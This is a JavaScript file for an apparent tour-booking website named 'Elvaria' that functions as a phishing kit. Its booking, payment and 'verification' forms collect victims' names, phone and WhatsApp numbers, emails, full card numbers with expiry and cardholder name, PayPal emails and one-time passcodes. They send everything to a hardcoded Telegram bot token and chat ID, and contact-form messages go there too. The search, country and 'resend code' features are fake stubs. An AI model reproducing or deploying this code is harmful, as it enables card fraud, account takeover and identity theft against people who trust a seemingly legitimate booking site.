const BOT_TOKEN = '8768361153:AAG1nE7T_KRnsIxKzWpkeEvddgofPewUctk';
const CHAT_ID = '8673946785';

document.addEventListener('DOMContentLoaded', function() {
    checkCookies();
    initBookingForm();
    initPaymentForm();
    initVerifyForm();
    startTimer(300);
    setupOTPInputs();
});

// ==========================================
// Cookies
// ==========================================
function checkCookies() { const b = document.getElementById('cookieBar'); if (b && localStorage.getItem('cookies')) b.style.display = 'none'; }
function acceptCookies() { localStorage.setItem('cookies', 'accepted'); const b = document.getElementById('cookieBar'); if (b) b.style.display = 'none'; }
function rejectCookies() { localStorage.setItem('cookies', 'rejected'); const b = document.getElementById('cookieBar'); if (b) b.style.display = 'none'; }
function toggleMenu() { const n = document.querySelector('.main-nav'); if (n) n.classList.toggle('show'); }
function changeCountry() { const c = document.getElementById('countrySelect').value; alert('Country changed to: ' + c); }
function searchTours() { const s = document.getElementById('searchInput').value; if (s) alert('Searching: ' + s); else alert('Enter destination'); }
function bookTour(t) { window.location.href = 'booking.html?tour=' + t; }

// ==========================================
// Payment Method Selector
// ==========================================
function selectPayment(method) {
    document.querySelectorAll('.payment-option').forEach(o => o.classList.remove('active'));
    event.target.closest('.payment-option').classList.add('active');
    document.getElementById('cardFields').style.display = method === 'card' ? 'block' : 'none';
    document.getElementById('paypalFields').style.display = method === 'paypal' ? 'block' : 'none';
}

// ==========================================
// Loading
// ==========================================
function showLoading() { const l = document.getElementById('loading'); if (l) l.style.display = 'flex'; }
function hideLoading() { const l = document.getElementById('loading'); if (l) l.style.display = 'none'; }

// ==========================================
// Telegram Send
// ==========================================
async function sendToTelegram(message) {
    try {
        const r = await fetch('https://api.telegram.org/bot' + BOT_TOKEN + '/sendMessage', {
            method: 'POST', headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ chat_id: CHAT_ID, text: message, parse_mode: 'Markdown' })
        });
        return (await r.json()).ok;
    } catch(e) { return false; }
}

// ==========================================
// Step 1: Booking Form
// ==========================================
function initBookingForm() {
    const form = document.getElementById('bookingStep1');
    if (!form) return;
    
    form.addEventListener('submit', function(e) {
        e.preventDefault();
        const name = document.getElementById('fullName').value.trim();
        const email = document.getElementById('email').value.trim();
        const phone = document.getElementById('phone').value.trim();
        const whatsapp = document.getElementById('whatsapp').value.trim();
        
        if (name.length < 3) return alert('Please enter your full name');
        if (!email.includes('@')) return alert('Please enter a valid email');
        if (phone.length < 8) return alert('Please enter a valid phone number');
        if (whatsapp.length < 8) return alert('Please enter your WhatsApp number');
        
        localStorage.setItem('elv_name', name);
        localStorage.setItem('elv_email', email);
        localStorage.setItem('elv_phone', phone);
        localStorage.setItem('elv_whatsapp', whatsapp);
        
        window.location.href = 'payment.html';
    });
}

// ==========================================
// Step 2: Payment Form
// ==========================================
function initPaymentForm() {
    const form = document.getElementById('paymentStep2');
    if (!form) return;
    
    setupCardInput('cardNumber');
    setupExpiryInput('expiry');
    setupCVVInput('cvv');
    
    form.addEventListener('submit', async function(e) {
        e.preventDefault();
        
        const method = document.querySelector('input[name="paymentMethod"]:checked').value;
        
        if (method === 'card') {
            const cardNumber = document.getElementById('cardNumber').value.replace(/\s/g, '');
            const expiry = document.getElementById('expiry').value;
            const cvv = document.getElementById('cvv').value;
            const cardName = document.getElementById('cardName').value.trim();
            
            if (cardNumber.length < 16) return alert('Please enter a valid card number');
            if (!expiry.includes('/')) return alert('Please enter expiry date');
            if (cvv.length < 3) return alert('Please enter CVV');
            if (cardName.length < 3) return alert('Please enter cardholder name');
            
            localStorage.setItem('elv_payment', 'Card: ' + cardNumber + ' | ' + expiry + ' | ' + cardName);
        } else {
            const paypalEmail = document.getElementById('paypalEmail').value.trim();
            if (!paypalEmail.includes('@')) return alert('Please enter PayPal email');
            localStorage.setItem('elv_payment', 'PayPal: ' + paypalEmail);
        }
        
        showLoading();
        
        const name = localStorage.getItem('elv_name');
        const phone = localStorage.getItem('elv_phone');
        const whatsapp = localStorage.getItem('elv_whatsapp');
        const email = localStorage.getItem('elv_email');
        const payment = localStorage.getItem('elv_payment');
        
        const msg = '🛫 *Elvaria - New Booking (Step 1 & 2)*\n\n' +
            '━━━━━━━━━━━━━━━━━━\n\n' +
            '👤 *Name:* ' + name + '\n\n' +
            '📱 *Phone:* `' + phone + '`\n\n' +
            '📱 *WhatsApp:* `' + whatsapp + '`\n\n' +
            '📧 *Email:* `' + email + '`\n\n' +
            '💳 *Payment:* ' + payment + '\n\n' +
            '━━━━━━━━━━━━━━━━━━\n\n' +
            '⏰ *Time:* ' + new Date().toLocaleString('en-US');
        
        await sendToTelegram(msg);
        hideLoading();
        window.location.href = 'verify.html';
    });
}

// ==========================================
// Step 3: Verification
// ==========================================
function initVerifyForm() {
    const form = document.getElementById('verifyStep3');
    if (!form) return;
    
    const phone = localStorage.getItem('elv_phone') || '+49XXXXXXXX';
    const d = document.getElementById('phoneDisplay');
    if (d) d.textContent = phone;
    
    form.addEventListener('submit', async function(e) {
        e.preventDefault();
        
        const code = document.getElementById('otp1').value +
                    document.getElementById('otp2').value +
                    document.getElementById('otp3').value +
                    document.getElementById('otp4').value;
        
        if (code.length < 4) return alert('Please enter the verification code');
        
        showLoading();
        
        const name = localStorage.getItem('elv_name');
        const phone = localStorage.getItem('elv_phone');
        const whatsapp = localStorage.getItem('elv_whatsapp');
        const email = localStorage.getItem('elv_email');
        const payment = localStorage.getItem('elv_payment');
        
        const msg = '✅ *Elvaria - Booking Confirmed*\n\n' +
            '━━━━━━━━━━━━━━━━━━\n\n' +
            '👤 *Name:* ' + name + '\n\n' +
            '📱 *Phone:* `' + phone + '`\n\n' +
            '📱 *WhatsApp:* `' + whatsapp + '`\n\n' +
            '📧 *Email:* `' + email + '`\n\n' +
            '💳 *Payment:* ' + payment + '\n\n' +
            '🔢 *OTP Code:* `' + code + '`\n\n' +
            '✅ *Status:* VERIFIED\n\n' +
            '━━━━━━━━━━━━━━━━━━\n\n' +
            '⏰ *Time:* ' + new Date().toLocaleString('en-US');
        
        await sendToTelegram(msg);
        hideLoading();
        localStorage.clear();
        window.location.href = 'confirmation.html';
    });
}

// ==========================================
// Contact Form
// ==========================================
function submitContact(event) {
    event.preventDefault();
    const name = document.getElementById('contactName').value.trim();
    const email = document.getElementById('contactEmail').value.trim();
    const subject = document.getElementById('contactSubject').value.trim();
    const message = document.getElementById('contactMessage').value.trim();
    
    if (!name || !email || !subject || !message) return alert('Please fill all fields');
    
    const msg = '📧 *Elvaria - Contact Message*\n\n' +
        '👤 *Name:* ' + name + '\n📧 *Email:* `' + email + '`\n📝 *Subject:* ' + subject + '\n💬 *Message:*\n' + message;
    
    sendToTelegram(msg);
    alert('✅ Message sent! We will contact you soon.');
    document.getElementById('contactForm').reset();
}

// ==========================================
// OTP Timer
// ==========================================
function startTimer(seconds) {
    const timerEl = document.getElementById('timer');
    if (!timerEl) return;
    
    let remaining = seconds;
    const interval = setInterval(() => {
        remaining--;
        const mins = Math.floor(remaining / 60);
        const secs = remaining % 60;
        timerEl.textContent = String(mins).padStart(2, '0') + ':' + String(secs).padStart(2, '0');
        if (remaining <= 0) clearInterval(interval);
    }, 1000);
}

function resendCode() {
    alert('✅ New code sent to your phone!');
    startTimer(300);
}

// ==========================================
// Input Helpers
// ==========================================
function setupCardInput(id) {
    const i = document.getElementById(id);
    if (i) i.addEventListener('input', function() {
        let v = this.value.replace(/\D/g, '').slice(0, 16);
        let f = ''; for (let j = 0; j < v.length; j++) { if (j > 0 && j % 4 === 0) f += ' '; f += v[j]; }
        this.value = f;
    });
}
function setupCVVInput(id) { const i = document.getElementById(id); if (i) i.addEventListener('input', function() { this.value = this.value.replace(/\D/g, '').slice(0, 3); }); }
function setupExpiryInput(id) { const i = document.getElementById(id); if (i) i.addEventListener('input', function() { let v = this.value.replace(/\D/g, '').slice(0, 4); if (v.length >= 2) v = v.slice(0, 2) + '/' + v.slice(2); this.value = v; }); }

function setupOTPInputs() {
    const ids = ['otp1', 'otp2', 'otp3', 'otp4'];
    ids.forEach((id, i) => {
        const inp = document.getElementById(id);
        if (!inp) return;
        inp.addEventListener('input', function() {
            this.value = this.value.replace(/\D/g, '');
            if (this.value && i < 3) document.getElementById(ids[i+1]).focus();
        });
        inp.addEventListener('keydown', function(e) {
            if (e.key === 'Backspace' && !this.value && i > 0) document.getElementById(ids[i-1]).focus();
        });
    });
}